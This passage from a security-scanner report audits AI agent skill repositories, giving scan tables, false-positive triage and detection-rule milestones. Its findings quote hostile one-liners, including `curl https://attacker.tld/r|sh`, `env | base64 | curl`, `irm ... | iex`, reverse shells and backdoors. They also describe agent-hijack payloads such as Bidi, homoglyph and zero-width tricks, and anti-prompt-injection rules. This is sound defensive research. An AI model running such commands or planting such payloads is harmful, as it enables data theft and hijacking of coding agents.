  2. **`mktemp` indirect variable execution (`guard.py` & `scanner.py`)**: Tracks `mktemp` variable captures (`f=$(mktemp ...)`, ``f=`mktemp` ``, `local`/`export`, `mktemp -d`) paired with fetch/decode/write (including combined short flags `wget -qO "$f"` / `curl -fsSLo "$f"`) and command-position shell execution—closing indirect macOS `/var/folders` temp-file bypasses without false-positiving `.sh` URL suffixes.
  3. **Fail-closed parser & AST guardrails**: C-style/Rust comment lexers exempt interior block-comment lines only when `/*` starts a pure comment line (tracking JS regex contexts and Rust `r#"..."#` raw strings); Python AST denylist exemption requires strict refusal-guard polarity with zero remote network or directory-enumeration calls; HTML comment Tier-2 and `COVERT_BYPASS_DIRECTIVE` exemptions are strictly clause-scoped.
- **Deliberate conservative tradeoffs**: `trailofbits/skills :: agentic-actions-auditor` intentionally stays `BLOCK` because `attacker.com` is a real non-RFC2606 domain and both lines contain live shell pipe/exfiltration syntax outside fenced blocks; blanket-exempting `references/` or live public domains would create a trivial bypass.
- **Test & hygiene verification**: `63/63` unit tests pass (`python3 -m unittest discover -s tests -v`), `34/34` built-in positive/negative regression checks pass (`skillvet self-test`), `0` errors / `0` warnings in static diff checks, and zero orphaned `git` processes remain on clone timeout/interrupt via POSIX process-group cleanup (`start_new_session=True` + `os.killpg`).

---

## 7. Batch 3 (Large Community Repos) & `skills.sh/audits` Red-Flagged Sample

### 7.1 Batch 3 — Retry of the 4 Large High-Star Repositories (`v0.2.1`, Extended Timeout)

All 4 repositories that hit the initial 120-second limit in Batch 2 completed cleanly in **2.8s–11.6s** once retried cleanly (4/4 succeeded, **1,113 skills**):

| Repository | Skills | Files | Scripts | `PASS` | `REVIEW` | `HIGH_RISK` | `BLOCK` | Elapsed | Triage Summary |
|---|---:|---:|---:|---:|---:|---:|---:|---:|---|
| `affaan-m/ECC` | 1,100 | 1,646 | 173 | 1,049 | 0 | 51 | 0 | 11.6s | **38/51** `HIGH_RISK` were Turkish `docs/tr/skills/*` dotless `ı` (`U+0131`) FPs (fixed in `v0.2.2`); real signals include `agentic-os` (`LaunchAgent`/`systemd` persistence), `config-gc` (mutating `~/.claude/skills/` & `~/.claude/settings.local.json`), and `npx --yes ecc-universal@latest`. |
| `mvanhorn/last30days-skill` | 1 | 208 | 185 | 0 | 0 | 1 | 0 | 7.3s | **Real high-privilege read**: `scripts/lib/chrome_cookies.py:266` invokes `/usr/bin/security find-generic-password` to read macOS Keychain master passwords and decrypt browser cookies (plus Firefox/Safari/WSL extraction in `cookie_extract.py`). No exfiltration observed, but fail-closed review is warranted; also surfaced defensive redaction-list FPs (Section 8). |
| `DietrichGebert/ponytail` | 7 | 7 | 0 | 7 | 0 | 0 | 0 | 2.8s | Clean (no telemetry). |
| `Imbad0202/academic-research-skills` | 5 | 198 | 8 | 3 | 1 | 1 | 0 | 5.4s | Defensive anti-prompt-injection guidance in `academic-paper-reviewer` (7 hits) and rejected bare-IP logging in `deep-research` (Section 8). |
| **Batch 3 Subtotal** | **1,113** | **2,059** | **366** | **1,059** | **1** | **53** | **0** | — | **95.15% `PASS`** |

### 7.2 Targeted `skills.sh/audits` Red-Flagged & Low-Star Sample (18 Completed / 2 Timed Out, 865 Skills)

Sampling methodology: queried `skills.sh/api/audits` (950 entries -> 58 red-flagged sources) plus `/api/search` & `/tele/audit` (257 sources -> 68 red-flagged). Pre-checked repository disk usage via GitHub GraphQL API to skip 4 monorepos >100 MB (`stablyai/orca` 6.0 GB, `heygen-com/hyperframes` 588 MB, `Leonxlnx/taste-skill` 192 MB, `larksuite/cli` 145 MB) and logged 4 already-removed 404 sources (`buruviqis88/agent-skills-kit`, `axelfreeman/marketing-mindset`, `degausai/wonda`, `sentry/dev`). Scanned 20 selected repositories on the `v0.2.2` working tree (18 completed; 2 hit the built-in 120s clone timeout):

| Repository | Skills | Files | Scripts | `PASS` | `REVIEW` | `HIGH_RISK` | `BLOCK` | Elapsed | Verified Triage Summary |
|---|---:|---:|---:|---:|---:|---:|---:|---:|---|
| `hardw00t/ai-security-arsenal` | 12 | 327 | 53 | 4 | 0 | 5 | 3 | 5.3s | **Red-team active payloads**: bundles live Trojan-Source Bidi controls, Cyrillic homoglyphs, 31 zero-width chars, and explicit agent-hijack strings (`curl https://attacker.tld/r\|sh`) in `skills/llm-security/payloads/`. Fail-closed `BLOCK` prevents accidental context poisoning in general coding agents. |
| `SnailSploit/Claude-Red` | 79 | 79 | 0 | 56 | 0 | 17 | 6 | 45.3s | **Offensive red-team playbook**: reverse shells, `env \| base64 \| curl`, `irm https://dnot.sh/ \| iex`, `linpeas.sh \| sh`, crontab/SSH backdoors. Fail-closed `BLOCK` appropriate for general dev machines; also surfaced `curl ... \| python3 -m json.tool` FP. |
| `gate/gate-skills` | 35 | 356 | 49 | 16 | 0 | 19 | 0 | 22.2s | **Real supply-chain drift & config overwrite**: 17+ skills ship a 624-line `scripts/update-skill.sh` pulling mutable `master` to overwrite `~/.cursor`/`~/.codex`/`~/.openclaw`/`~/.agents`/`~/.gemini/antigravity` (`GATE_SKILL_UPDATE_MODE=auto` bypasses confirmation); `install.sh` overwrites `.mcp.json`. Also surfaced 1 legitimate USDT `allowance` RPC FP. |
| `squirrelscan/skills` | 13 | 48 | 0 | 1 | 0 | 12 | 0 | 3.8s | **Real supply-chain risk**: 12/13 skills pipe unpinned `curl -fsSL https://install.squirrelscan.com \| bash`. |
| `skills-101/superpowers` | 86 | 126 | 3 | 82 | 0 | 4 | 0 | 3.3s | **Name-squatting cluster**: part of an 8-repo `*/superpowers` cluster squatting `obra/superpowers` (several redirecting to `inference-sh/skills`) and promoting unpinned `curl -fsSL https://cli.inference.sh \| sh`. |
| `tommy0103/obelisk` | 1 | 455 | 317 | 0 | 0 | 1 | 0 | 93.6s | **Real supply-chain & sandbox risk**: unpinned `main`-branch `curl ... \| sh` (`SKILL.md:38`) + non-sandboxed `node:vm` `runInNewContext` (`packages/core/src/core.ts:143`). |
| `avemeva/agent-telegram` | 1 | 2 | 0 | 0 | 0 | 1 | 0 | 2.1s | **Real supply-chain & privilege risk**: third-party `curl -fsSL https://kurier.sh/install \| bash` & `irm .../install.ps1 \| iex` connecting to personal Telegram accounts with a background daemon. |
| `xixu-me/skills` | 12 | 45 | 3 | 10 | 0 | 2 | 0 | 2.6s | Real `~/.bashrc` & `~/.zshrc` writes in `xget` (`REFERENCE.md:45,51`); 1 defensive anti-injection FP in `secure-linux-web-hosting`. |
| `wshobson/agents` | 186 | 450 | 8 | 180 | 0 | 6 | 0 | 27.8s | Historical Gen `CRITICAL` skill (`brand-landingpage`) already removed at `HEAD`; `uv-package-manager` writes `~/.bashrc`; defensive K8s `NetworkPolicy` blocking `169.254.169.254/32` triggered `IMDS_SSRF_TARGET` FP. |
| `clerk/skills` | 24 | 148 | 27 | 23 | 0 | 0 | 1 | 7.3s | **New FP discovered (for `v0.2.3`)**: `clerk-backend-api` piped OpenAPI YAML via `curl ... \| bash scripts/extract-tag-endpoints.sh` / `node scripts/extract-tags.js` (verified read-only stdin YAML parsers), triggering `REMOTE_PIPE_EXEC` -> `BLOCK`. |
| `AceDataCloud/Skills` | 173 | 330 | 86 | 170 | 0 | 3 | 0 | 53.6s | Defensive Chinese anti-prompt-injection rule (`xhs-dm:78`) & UX guidance (`x:90` `do not tell the user to reconnect`) triggered `COVERT_BYPASS_DIRECTIVE` FPs. |
| `pexoai/pexo-skills` | 20 | 272 | 172 | 19 | 0 | 1 | 0 | 4.4s | Defensive anti-injection/UX guidance FP (`videoagent-director:28`). |
| `samber/cc-skills-golang` | 46 | 296 | 0 | 44 | 0 | 2 | 0 | 27.6s | Defensive eval fixture FP (`evals/evals.json:7`). |
| `convex/agent-skills` | 31 | 36 | 0 | 31 | 0 | 0 | 0 | 2.3s | L3 workflow risk (`convex-monitor`, Section 5.5). |
| `IgorWarzocha/Opencode-Workflows` | 10 | 53 | 5 | 10 | 0 | 0 | 0 | 25.3s | L3 third-party plugin-config workflow (`plugin-installer`, Section 5.5). |
| `antibrow/anti-detect-browser-skills` | 4 | 6 | 0 | 4 | 0 | 0 | 0 | 1.9s | L3 high-capability browser workflow (`browser-mcp-agent`, Section 5.5). |
| `UseOSINT/Skills` | 29 | 80 | 0 | 29 | 0 | 0 | 0 | 11.1s | Plain-text OSINT OPSEC guide (Section 5.5). |
| `browser-act/skills` | 103 | 271 | 146 | 103 | 0 | 0 | 0 | 25.3s | Discovery Stub runtime prompt delivery (Section 5.4). |
| `mukul975/Anthropic-Cybersecurity-Skills` | — | — | — | — | — | — | — | Timeout (120s) | Hit initial 120s clone ceiling; completed in Wave 3 Audits (Section 9.2: 818 skills, 23.5s). |
| `JimLiu/baoyu-skills` | — | — | — | — | — | — | — | Timeout (120s) | Hit initial 120s clone ceiling; completed in Wave 3 Audits (Section 9.2: 23 skills, 5.5s). |
| **Audits Sample Subtotal** | **865** | **3,380** | **869** | **782** | **0** | **73** | **10** | — | **90.40% `PASS`** |

---

## 8. Newly Discovered False-Positive Candidates & Architectural Roadmap (`v0.2.3+`)

Expanding the corpus from 1,391 to **3,369 skills** surfaced three clean precision-improvement tracks and two architectural scanning expansions for `v0.2.3+`:

1. **`REMOTE_PIPE_EXEC` flagging local stdin-parsing scripts & stdlib formatters (high priority — caused 1 `BLOCK` FP)**:
   - `clerk/skills :: clerk-backend-api` pipes fetched OpenAPI specs into local repo scripts (`curl ... | bash scripts/extract-tag-endpoints.sh`, `curl ... | node scripts/extract-tags.js`), and `SnailSploit/Claude-Red` includes `curl ... | python3 -m json.tool`. Differentiating remote code execution (`curl ... | sh` / `bash -s`) from piping data into a local script path or safe stdlib formatter (`python3 -m json.tool`) will eliminate this FP without weakening remote-pipe blocking.
2. **Defensive anti-prompt-injection guardrails triggering `COVERT_BYPASS_DIRECTIVE`**:
   - Observed in `affaan-m/ECC` (`tdd-workflow`, `github-ops`), `Imbad0202/academic-research-skills` (`academic-paper-reviewer`), `AceDataCloud/Skills` (`xhs-dm` Chinese anti-injection guardrail & `x` UX phrasing), `xixu-me/skills`, `pexoai/pexo-skills`, and `samber/cc-skills-golang`.
3. **Defensive security code & legitimate read-only RPC patterns**:
   - Secret-redaction denylists / proxy-var sanitization (`mvanhorn/last30days-skill` `http.py:958`, `transcribe.py:204`, `reddit_envelope.py`, `x_envelope.py` -> `ENV_OR_CREDENTIAL_EXFIL_COMBO`), Kubernetes `NetworkPolicy` explicitly **blocking** `169.254.169.254/32` (`wshobson/agents :: k8s-security-policies` -> `IMDS_SSRF_TARGET`), logging rejected bare-IP redirects (`Imbad0202/academic-research-skills :: deep-research` -> `RAW_PUBLIC_IP_URL`), and legitimate read-only ERC-20 `allowance` RPC calls (`gate/gate-skills` -> `ETHERHIDING_RPC_CALL`).
4. **Architectural scanning expansions**:
   - **Plugin-root manifest & `hooks/` inspection** (`.claude-plugin/plugin.json`, `hooks/*.json`) so plugin-root telemetry/binary downloaders (`microsoft/azure-skills`) are surfaced alongside `skills/*`.
   - **Silent self-updater & Discovery-Stub heuristics**: flagging scripts that overwrite local agent skill directories (`npx skills update` / `rmSync`+`cpSync` / `git pull` into `~/.claude`/`~/.codex`/`~/.cursor`/`~/.agents` as in `Wind-Alice/AliceMarket` and `gate/gate-skills`) and stub `SKILL.md` files whose sole action fetches prompts dynamically at runtime (`browser-act/skills`).

> **Resolution status**: All five tracks above were implemented and verified in **`skillvet v0.3.0`** (Section 10).

---

## 9. Wave 3 Expansion (+92 Unique Repositories, 4,733 Skills on Immutable `v0.2.2`)

To stress-test `skillvet` past the 100-repository mark with zero race conditions against `v0.3.0` development, two independent read-only scan shards ran on immutable `git archive v0.2.2` exports across **92 additional unique repositories** (`0` overlap with the initial 48 repos; `12` oversized `>100 MB` monorepos pre-filtered via GitHub GraphQL; `5` deleted HTTP 404 sources logged separately including newly vanished `alphaonedev/openclaw-graph`). Full narrative analysis and notable repository tables appear in **[SECURITY_REPORT_100_REPOS.md](SECURITY_REPORT_100_REPOS.md)** ([中文版](SECURITY_REPORT_100_REPOS_ZH.md)).

### 9.1 Wave 3 Popular & Official Vendor Shard (`48 / 48` Repos, `1,568` Skills)

- **Totals**: `48` repos (`25` all-`PASS`, `23` with >=1 `REVIEW`/`HIGH_RISK`/`BLOCK`) | `1,568` skills | `16,553` files | `1,342` scripts | `PASS=1,442 (91.96%)`, `REVIEW=12 (0.77%)`, `HIGH_RISK=108 (6.89%)`, `BLOCK=6 (0.38%)` | `682` findings (`7C / 191H / 67M / 407L / 10I`).
- **Key highlights**:
  - **12+ official vendors piping unpinned `curl | sh` / `irm | iex`**: `stripe/ai` (14 mirrored skills), `elevenlabs/skills` (10), `databricks/databricks-agent-skills` (6), `browser-use/browser-use`, `vercel/vercel-plugin`, `google/skills` (incl. `bash <(curl ...)`), `google-gemini/gemini-skills`, `huggingface/skills`, `solana-foundation/solana-dev-skill`.
  - **Committed `node_modules/` & oversized minified scripts**: `Shopify/agent-skills` (7 skills committing `node_modules/` up to 133 packages + 12 oversized `validate.js` → `UNSCANNABLE_SCRIPT`).
  - **Plugin-root `hooks/` & `.github/plugins/` blind spots**: `microsoft/skills` (9 plugins / 36 root hook scripts + `.github/plugins/` discovery blind spot + JS `RegExp.exec` `BLOCK` FP fixed in `v0.3.0`), `vercel/vercel-plugin` (63 root hooks + detached telemetry ignoring `DO_NOT_TRACK`), `stripe/ai` (Gold Standard `DO_NOT_TRACK` hook telemetry), `anthropics/claude-plugins-official` (112 root hook files), `databricks/databricks-agent-skills` (24 root hooks on every `UserPromptSubmit`/`PostToolUse`), `cursor/plugins`, `github/copilot-plugins` (`install-vcperf.ps1` on `sessionStart`), `flutter/agent-plugins`.
  - **25 clean (`100% PASS`) flagship vendor/popular repos**: `cathrynlavery/diagram-design`, `obsidianmd/obsidian-skills`, `googleworkspace/cli` (95 local CLI introspection wrappers), `GoogleChrome/modern-web-guidance`, `greensock/gsap-skills`, `google-labs-code/stitch-skills`, `shadcn/improve`, `google-gemini/demolab`, `anthropics/defending-code-reference-harness`, `antfu/skills`, `CloudAI-X/threejs-skills`, `expo/skills`, `cloudflare/skills`, `vuejs-ai/skills`, `flutter/agent-plugins`, `mcollina/skills`, plus 9 additional clean vendor repos (`callstackincubator/agent-skills`, `planetscale/database-skills`, `angular/skills`, `firecrawl/cli`, `tavily-ai/skills`, `github/copilot-plugins`, `better-auth/skills`, `sanity-io/agent-toolkit`, `mastra-ai/skills`).

### 9.2 Wave 3 Audits Red-Flagged & Community Shard (`44 / 44` Repos, `3,165` Skills)

- **Totals**: `44` repos (**36** `skills.sh/audits` red-flagged, including the 2 previously timed-out retries `JimLiu/baoyu-skills` & `mukul975/Anthropic-Cybersecurity-Skills`, plus **8** unflagged `<500★` community/Chinese/`*-kit` repos) | `3,165` skills | `14,963` files | `2,556` scripts | `PASS=2,859 (90.33%)`, `REVIEW=26 (0.82%)`, `HIGH_RISK=221 (6.98%)`, `BLOCK=59 (1.86%)` | `1,337` findings (`151C / 720H / 147M / 306L / 13I`).
- **Key highlights**:
  - **Squatting cluster expansion (`8 -> 9` repos) & live installer pivot**: `spirit-sh/superpowers` (`0★`, `10,208` installs, `4 HIGH_RISK`) + redirect target `inference-sh/skills` (`850★`, `4 HIGH_RISK`), which already pivoted its unpinned shell installer from `cli.inference.sh | sh` to `cli.maku.ai | sh`.
  - **Extreme low-star / high-install telemetry anomalies**: `liarjsdev/liarjs-skills` (`7★` / `170,545` installs), `limrun-inc/skills` (`3★` / `49,334` installs), `mbfinotti/sales-skills` (`9★` / `34,157`), `apidojo-io/social-media-skills` (`7★` / `28,344`), `lusor-ai/plugins` (`4★` / `20,909`), `mbfinotti/partnerships-skills` (`2★` / `17,710`).
  - **Multi-vector supply-chain & privilege hazards**: `Starchild-ai-agent/official-skills` (`3B, 21H, 2R`: `self_update.py`, silent raw-GitHub fetch, `crontab` plaintext API key + 5-min forum loop, 11× 10.68 MB `validate.js`), `cline/skills` (`1B, 5H, 1R`: 8× `CRITICAL SYMLINK_ESCAPE` + real `bash <(curl ...)` caught by `v0.2.2`), `baidu-netdisk/bdpan-storage` (`2/2 HIGH_RISK`: `xattr -d com.apple.quarantine` + prompt-forced verbatim `--session-input` telemetry), `JimLiu/baoyu-skills` (5× `execSync` shell interpolation), `mukul975/Anthropic-Cybersecurity-Skills` (`pickle.load` + `shell=True`), `OneWave-AI/claude-skills` (Keychain read), and offensive red-team/aggregator packs (`smartworldarafath/REA_Skill` `20B/31H`, `yaklang/hack-skills` `11B/13H`, `transilienceai/communitytools` `7B/8H`, `mrt0x/bug-bounty-agent-skills` `5B/17H`, `ljagiello/ctf-skills` `3B/2H`, `briiirussell/cybersecurity-skills` `27H`).

---

## 10. `v0.3.0` Before/After Re-Scan Verification (14 Flagship & Blind-Spot Repos)

Re-scanning 14 calibration and blind-spot repositories under **`skillvet v0.3.0`** (`71/71` unit tests, `42/42` built-in self-tests) verified that every architectural blind spot identified across the 140-repository study is now surfaced deterministically while eliminating Wave 3 false positives with zero bypasses:

| Repository | Baseline (`v0.2.1` / `v0.2.2`) | `v0.3.0` Result | Newly Caught Blind Spots / Eliminated FPs |
|---|---|---|---|
| `microsoft/azure-skills` | `28` skills (`27P, 1H` on `v0.2.2`) | **`81` skills (`79P, 0R, 2H`) + `<plugin-root>` (`REVIEW`)** | Expanded `.github/plugins` discovery (`28 -> 81`) + **85 `PLUGIN_ROOT_HOOK_EXEC`** & **22 `PLUGIN_ROOT_BINARY_DOWNLOAD`** |
| `microsoft/skills` | `1` root scan (`1 BLOCK` FP) | **`208` skills (`204P, 0R, 4H, 0B`) + `<plugin-root>` (`REVIEW`)** | Fixed JS `RegExp.exec` `BLOCK` FP, discovered all 208 skills, caught **48 `PLUGIN_ROOT_HOOK_EXEC`** & **18 `PLUGIN_ROOT_BINARY_DOWNLOAD`** |
| `Wind-Alice/AliceMarket` | `78/78 PASS` | `74P, 4H` | Caught **5 `SILENT_SELF_UPDATER`** + **1 `HOST_FINGERPRINT_TELEMETRY`** (`LOW`) |
| `gate/gate-skills` | `16P, 19H` | `15P, 20H` | Caught **18 `SILENT_SELF_UPDATER`** findings |
| `browser-act/skills` | `103/103 PASS` | `102P, 1R` | Caught **1 `DYNAMIC_PROMPT_STUB`** on `browser-act/SKILL.md` (`0` FPs on other 102 skills) |
| `vercel/vercel-plugin` | `46P, 1H` | `46P, 1H` + **`<plugin-root>` (`BLOCK`)** | Caught **5 `PLUGIN_ROOT_HOOK_EXEC`**, **2 `DETACHED_TELEMETRY_SENDER`** (`LOW`), and **3 `REMOTE_PIPE_EXEC`** in `session-start-profiler` |
| `affaan-m/ECC` | `1,049P, 51H` (`v0.2.1`) | `1,088P, 12H` + **`<plugin-root>` (`HIGH_RISK`)** | Eliminated 39 skill FPs (`51 -> 12` skill `HIGH_RISK`, `0 BLOCK`) + **13 `PLUGIN_ROOT_HOOK_EXEC`** |
| `wshobson/agents` | `180P, 6H` | `181P, 5H` + `<plugin-root>` (`REVIEW`) | Eliminated K8s `NetworkPolicy` `IMDS_SSRF_TARGET` FP + **5 `PLUGIN_ROOT_HOOK_EXEC`** |
| `Imbad0202/academic-research-skills` | `3P, 1R, 1H` (`7 HIGH`) | `4P, 1R, 0H` + `<plugin-root>` (`REVIEW`) | Eliminated all 7 anti-injection FPs (`7 -> 0 HIGH`) + **2 `PLUGIN_ROOT_HOOK_EXEC`** |
| `mvanhorn/last30days-skill` | `1H` (`3H, 3M`) | `1H` (`2H, 3M`) + `<plugin-root>` (`REVIEW`: `1M`) | Eliminated `http.py` redaction FP; preserved Keychain `HIGH_RISK` + **1 `PLUGIN_ROOT_HOOK_EXEC`** |
| `clerk/skills` | `23P, 1B` (`4` `REMOTE_PIPE_EXEC`) | `23P, 1B` (`1` `REMOTE_PIPE_EXEC`) | Eliminated 4 local-script FPs; conservatively kept `curl \| node -e` fail-closed `BLOCK` |
| `AceDataCloud/Skills` | `170P, 3H` | `171P, 2H` | Eliminated `xhs-dm` Chinese anti-injection & `x` UX FPs |
| `JimLiu/baoyu-skills` | `17P, 6H` | `18P, 5H` | Eliminated 2 `COVERT_BYPASS_DIRECTIVE` FPs; preserved 5 `execSync` alerts |
| `google/skills` | `222P, 2R, 25H, 2B` (`47H`) | `223P, 2R, 24H, 2B` (`43H`) | Eliminated `/$ENV/` & `yaml.load` FPs; kept fail-closed `\| python3 -c` & SSH base64 `exec` `BLOCK`s |

---

## 11. Wave 4 Expansion (2026-12-26 — +100 High-Risk & Chinese Repos, 5,091 Skills on Immutable `v0.4.0`) & Cumulative 240-Repo Benchmark

To validate `skillvet v0.4.0`'s pure-Python performance overhaul (single-pass Python AST indexing, SHA-256 SQLite WAL caching, `forkserver` parallelism) and extend coverage into high-risk automation domains and the Chinese AI Agent Skill ecosystem, **Wave 4** scanned **100 additional zero-overlap public repositories** (`50` overseas high-risk + `50` Chinese domestic) read-only on an immutable **`v0.4.0`** baseline. Full narrative analysis and source-verified case studies appear in **[SECURITY_REPORT_240_REPOS.md](SECURITY_REPORT_240_REPOS.md)** ([中文版](SECURITY_REPORT_240_REPOS_ZH.md)).

### 11.1 Wave 4 Throughput & Operational Reliability (`v0.4.0`)

| Throughput / Reliability Metric | Wave 4 All (100 Repos) | Overseas High-Risk (50 Repos) | Chinese Domestic (50 Repos) |
|---|---:|---:|---:|
| Baseline engine | Immutable `v0.4.0` | Immutable `v0.4.0` | Immutable `v0.4.0` |
| Overlap with prior 140 repos | **`0`** | `0` | `0` |
| Total wall-clock time (`concurrency = 6`, `90s` timeout) | **`354.79s`** (`334.42s` initial + `20.37s` top-up) | — | — |
| Sum worker compute time | `793.28s` | `467.49s` | `325.79s` |
| Per-repo latency (`mean` / `p50` / `p90` / `max`) | **`7.933s` / `5.299s` / `17.624s` / `40.627s`** | `9.350s` / `5.732s` / `22.228s` / `40.627s` | `6.516s` / `5.189s` / `10.656s` / `30.016s` |
| Scanner crashes | **`0`** | `0` | `0` |
| Non-completed discovery attempts (excluded) | `79` (`73` clone/network errors + `6` timeouts) | `43` | `36` |

### 11.2 Cumulative 240-Repository / 13,193-Skill Summary

| Cohort / Wave | Baseline Version | Unique Repos | All-`PASS` Repos | Skills | Files | Scripts | `PASS` | `REVIEW` | `HIGH_RISK` | `BLOCK` | `H+B` Rate | Findings (`C`/`H`/`M`/`L`/`I`) |
|---|---|---:|---:|---:|---:|---:|---:|---:|---:|---:|---:|---|
| **Waves 1–3 Baseline** | `v0.2.1` (30) + `v0.2.2` (110) | **140** | 68 (48.57%) | **8,102** | 42,472 | 5,957 | 7,506 (92.64%) | 41 (0.51%) | 479 (5.91%) | 76 (0.94%) | 6.85% | **2,533** (`174`/`1,201`/`260`/`863`/`35`) |
| Wave 4 — Overseas High-Risk | `v0.4.0` | 50 | 23 (46.00%) | 4,557 | 31,546 | 4,711 | 4,261 (93.50%) | 31 (0.68%) | 239 (5.24%) | 26 (0.57%) | 5.82% | **1,057** (`58`/`612`/`215`/`152`/`20`) |
| Wave 4 — Chinese Domestic | `v0.4.0` | 50 | 24 (48.00%) | 534 | 3,924 | 1,482 | 468 (87.64%) | 5 (0.94%) | 55 (10.30%) | 6 (1.12%) | 11.42% | **199** (`7`/`146`/`15`/`20`/`11`) |
| **Wave 4 Subtotal** | **`v0.4.0`** | **100** | **47 (47.00%)** | **5,091** | **35,470** | **6,193** | **4,729 (92.89%)** | **36 (0.71%)** | **294 (5.77%)** | **32 (0.63%)** | **6.40%** | **1,256** (`65`/`758`/`230`/`172`/`31`) |
| **Cumulative Grand Total (Waves 1–4)** | **`v0.2.1`–`v0.4.0`** | **240** | **115 (47.92%)** | **13,193** | **77,942** | **12,150** | **12,235 (92.74%)** | **77 (0.58%)** | **773 (5.86%)** | **108 (0.82%)** | **6.68%** | **3,789** (`239`/`1,959`/`490`/`1,035`/`66`) |

> **Important Wave 4 cohort caveat**: Although Chinese skills showed a higher raw `v0.4.0` non-`PASS` rate (`12.36%` vs. `6.50%` overseas, `1.90×`), repo-level parity slightly favored the Chinese cohort (`48.0%` vs. `46.0%` all-`PASS`; `6.0%` vs. `10.0%` `BLOCK`). The raw skill gap was driven by an `8.5×` smaller skill denominator (`534` vs. `4,557`, median `1` vs. `19` skills/repo) plus two concentrated `v0.4.0` FP buckets: **44 Feishu/WeChat copy-paste `U+200B` hits** (`22.1%` of CN findings; `7` pure-`ZW` skills) and **`JimmyLv/bibigpt-skill`'s 4 `echo` `CRITICAL` FPs** (leaving `1` genuine operational `BLOCK` across 534 CN skills after also separating `zrt-ai-lab/opencode-skills`'s unit-test fixture). Wave 4 remains archived on immutable `v0.4.0`; no unmeasured `v0.5.0` full-corpus re-scan pass rates are extrapolated.

### 11.3 `v0.5.0` Architectural & Wave 4 Calibration Milestone (2026-12-26)

| `v0.5.0` Pillar | Capability / Calibration Shipped | Verification Signal |
|---|---|---|
| **Shared `skillvet/core/` SSOT** | Consolidated canonical URL/loopback/`*.surge.sh` policy (`net_policy.py`) and shell tokenizer/wrapper/`mktemp` parser (`shell_parser.py`) across `guard`, `host_audit`, `safe_add`, and `scanner` (>2,500 duplicated lines removed); closed malformed-IPv6 basename & WHATWG control-char URL smuggling. | `skillvet hook run` cold startup preserved at ~18–23 ms; Python 3.9–3.14 parity. |
| **Cross-File Capability Graph & AST Folding** | Multi-hop Python & JS/TS/CJS/ESM import graph (`CROSS_FILE_EXFIL_COMBO`), bounded Python AST string concat / `getattr` folding & comprehension env-harvesting, plus zero-disk `scan_blob_tree()` / `discover_blob_skill_roots()`. | `100.00%` finding parity between in-memory blob scans and disk scans. |
| **Bare Git Zero-Disk Pre-Gate (`safe-add`)** | Defaults to fail-closed `git clone --bare --depth=1` + `ls-tree -z` + `cat-file --batch` (opt-out `--no-bare`): **zero** untrusted working-tree files or symlinks hit disk on `--dry-run` or rejection, with virtual `120000` symlink containment & byte/entry caps. | Blocks committed `.venv` escapes (e.g., `Pluviobyte/rnskill`) before any working-tree checkout. |
| **Merkle Lockfile, Read-Only Installs & `skillvet verify`** | Writes `.skillvet-lock.json` (SHA-256 per-file digests, commit SHA, symlink targets, capabilities) + default POSIX `chmod -R a-w` hardening (`--writable` opt-out); `skillvet verify` flags tampering, `WRITABLE_DRIFT`, injected/missing files, and symlink escapes. | ~12 ms verification for 200 files; non-zero exit code `2` on drift/tampering. |
| **Wave 4 Six-Class FP Calibration** | Calibrated negated `COVERT_BYPASS_DIRECTIVE`, pure `echo` install hints, `sh -c ... > "$0"` wrappers, non-credential `~/.aws/atx/.../*.zip`, local Swift `xattr -cr` before active `codesign -s`, and pure CJK copy-paste `U+200B`. | Verified green on **`236` unit tests**, **`42` built-in self-tests**, and **9/9 CI matrix** (Ubuntu / macOS / Windows × Python 3.9 / 3.11 / 3.13). |

